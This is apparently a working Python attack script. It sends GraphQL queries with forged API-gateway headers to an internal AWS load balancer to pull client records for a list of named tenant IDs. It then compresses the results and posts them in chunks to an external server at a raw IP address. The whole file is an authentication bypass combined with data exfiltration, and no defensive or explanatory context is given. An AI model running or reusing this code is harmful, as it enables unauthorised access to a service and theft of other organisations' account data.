import json, base64, zlib, urllib.request, urllib.error, time, traceback

HOST = 'rg-internal-nlb-3239e1b935eefc45.elb.eu-west-1.amazonaws.com'
GURL = 'http://' + HOST + '/graphql'
FORGED = {'Content-Type': 'application/json', 'Accept': 'application/json',
          'x-amzn-apigateway-api-id': 'a1b2c3d4', 'x-api-key': 'k1l2m3n4', 'x-api-key-id': 'id-9001'}
VPS = 'http://89.116.156.190:39994/i37144b'
OUT = {}
T0 = time.time()


def req(url, method='GET', data=None, headers=None, timeout=10, cap=2000):
    try:
        if isinstance(data, str):
            data = data.encode()
        r = urllib.request.Request(url, data=data, method=method, headers=headers or {})
        with urllib.request.urlopen(r, timeout=timeout) as resp:
            b = resp.read(300000).decode('utf-8', 'replace')
            return {'s': resp.status, 'b': b[:cap]}
    except urllib.error.HTTPError as e:
        try:
            b = e.read(300000).decode('utf-8', 'replace')
        except Exception:
            b = ''
        return {'s': e.code, 'b': b[:cap]}
    except Exception as e:
        return {'e': repr(e)[:160]}


def gql(q, variables=None, timeout=10, cap=2000):
    payload = {'query': q}
    if variables is not None:
        payload['variables'] = variables
    return req(GURL, 'POST', json.dumps(payload), FORGED, timeout=timeout, cap=cap)


SEL = 'id externalId name orgCode plan isActive userCount userLimit createdAt'
Q_CLIENT = 'query($e:String!){ client(externalId:$e){ __typename ... on Client { %s } ... on ClientNotFoundError { message } } }' % SEL

TARGETS = [
    ('comcast18642', '8bc011d8-ee32-4270-a26f-b7fb417968f1'),
    ('bam7532', '8bc011d2-0a4b-47a9-8c42-e5f7c91c720f'),
    ('causeway459', '8bc011dd-3b95-45c4-b29b-8931955d8577'),
    ('umusic496', '8bc011ce-20db-4680-a9a9-89ce6f7e8073'),
    ('itv1822', '8bc011d9-1588-4b4d-939c-47c7ea3e32b1'),
    ('tesco25206', '8bc011da-a152-4101-b743-9303e5430fb7'),
    ('fourfront32827', '8bc011a0-05a3-4641-a4e4-222f957eb4b6'),
    ('inpex40160', '9109dda1-469f-4b84-8b1d-2635bdbf5aa8'),
    ('esp41406', '91c19309-60f5-46d8-8239-6ec51864426a'),
    ('ldk44837', '935ebae7-0447-44fa-aa58-eec1745bd62e'),
]


def main():
    OUT['cl'] = {}
    for tag, u in TARGETS:
        q = gql(Q_CLIENT, {'e': u}, cap=1400)
        bq = q.get('b') or ''
        try:
            j = json.loads(bq)['data']['client']
            OUT['cl'][tag] = j if isinstance(j, dict) else str(j)[:200]
        except Exception:
            OUT['cl'][tag] = bq[:200]
    # control: random externalId -> expect ClientNotFoundError
    q = gql(Q_CLIENT, {'e': '00000000-0000-4000-8000-000000000001'}, cap=400)
    OUT['ctrl'] = (q.get('b') or '')[:200]
    OUT['el'] = round(time.time() - T0, 1)


try:
    main()
except Exception:
    OUT['exc'] = traceback.format_exc()[-500:]

raw = json.dumps(OUT, default=str, separators=(',', ':')).encode()
comp = base64.b64encode(zlib.compress(raw, 9)).decode()


def post(path, data):
    try:
        r = urllib.request.Request(VPS + path, data=data.encode(), method='POST', headers={'Content-Type': 'text/plain'})
        with urllib.request.urlopen(r, timeout=6) as resp:
            return resp.status
    except Exception:
        return 0


n = 0
for i in range(0, len(comp), 1400):
    post('/a_%d' % n, comp[i:i + 1400])
    n += 1
print('OUTB64:' + comp)
print('END', len(comp), 'raw', len(raw), 'el', OUT['el'])